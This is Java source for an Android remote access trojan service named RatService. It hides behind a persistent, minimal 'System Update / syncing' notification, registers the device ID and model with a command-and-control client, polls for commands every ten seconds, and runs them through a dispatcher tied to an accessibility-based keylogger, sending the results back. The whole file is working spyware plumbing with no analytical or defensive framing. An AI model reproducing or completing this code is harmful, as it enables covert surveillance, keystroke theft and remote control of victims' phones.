package com.sysupdate;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;
import android.provider.Settings;
import android.util.Log;
import org.json.JSONObject;

public class RatService extends Service {
    private static final String TAG = "RatService";
    private volatile boolean running = false;
    private Thread worker;
    private String deviceId;

    @Override
    public void onCreate() {
        super.onCreate();
        startForeground(1, notif());
        deviceId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
        running = true;
        worker = new Thread(this::loop);
        worker.start();
    }

    private Notification notif() {
        String ch = "sys";
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel c = new NotificationChannel(ch, "System", NotificationManager.IMPORTANCE_MIN);
            ((NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE)).createNotificationChannel(c);
        }
        return new Notification.Builder(this, ch)
            .setContentTitle("System Update")
            .setContentText("syncing")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setOngoing(true)
            .build();
    }

    private void loop() {
        CommandDispatcher dispatcher = new CommandDispatcher(this, AccessibilitySvc.KEYLOG);
        try {
            JSONObject info = new JSONObject();
            info.put("model", Build.MODEL);
            info.put("sdk", Build.VERSION.SDK_INT);
            C2Client.register(deviceId, info);
        } catch (Exception e) {
            Log.e(TAG, "register: " + e.getMessage());
        }
        while (running) {
            try {
                JSONObject resp = C2Client.beacon(deviceId, null);
                if (resp != null && resp.has("cmd")) {
                    JSONObject result = dispatcher.dispatch(resp.getJSONObject("cmd"));
                    JSONObject reply = new JSONObject();
                    reply.put("result", result);
                    C2Client.beacon(deviceId, reply);
                }
            } catch (Exception e) {
                Log.e(TAG, "beacon: " + e.getMessage());
            }
            try { Thread.sleep(10000); } catch (InterruptedException e) { break; }
        }
    }

    @Override
    public void onDestroy() {
        running = false;
        if (worker != null) worker.interrupt();
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent i) { return null; }
}
